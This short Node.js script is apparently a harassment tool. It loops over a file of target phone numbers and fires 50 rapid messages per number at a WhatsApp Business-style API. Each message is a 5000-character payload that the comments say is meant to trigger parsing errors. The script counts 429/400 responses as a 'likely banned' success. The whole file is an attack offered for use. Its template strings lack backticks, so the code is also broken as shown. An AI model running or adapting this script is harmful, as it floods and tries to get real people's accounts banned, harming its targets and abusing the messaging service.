const axios = require('axios');
const fs = require('fs');

// Load target numbers from a list
const targets = fs.readFileSync('targets.txt', 'utf8').split('\n').filter(Boolean);

const API_URL = 'https://waba-api.example.com/v1/messages'; // Replace with your endpoint
const TOKEN = 'YOUR_ACCESS_TOKEN';

async function banUser(targetNumber) {
  try {
    await axios.post(API_URL, {
      to: targetNumber,
      type: 'text',
      text: { body: 'x'.repeat(5000) } // Payload designed to trigger parsing errors or limits
    }, {
      headers: { 'Authorization': Bearer ${TOKEN} }
    });
    console.log(Sent payload to ${targetNumber});
  } catch (error) {
    if (error.response && (error.response.status === 429 || error.response.status === 400)) {
      console.log(SUCCESS: ${targetNumber} likely banned or throttled.);
    } else {
      console.log(Error with ${targetNumber}:, error.message);
    }
  }
}

// Launch rapid-fire attacks
targets.forEach(async (num) => {
  for (let i = 0; i < 50; i++) {
    await banUser(num);
    await new Promise(r => setTimeout(r, 100)); // 100ms delay between hits
  }
});
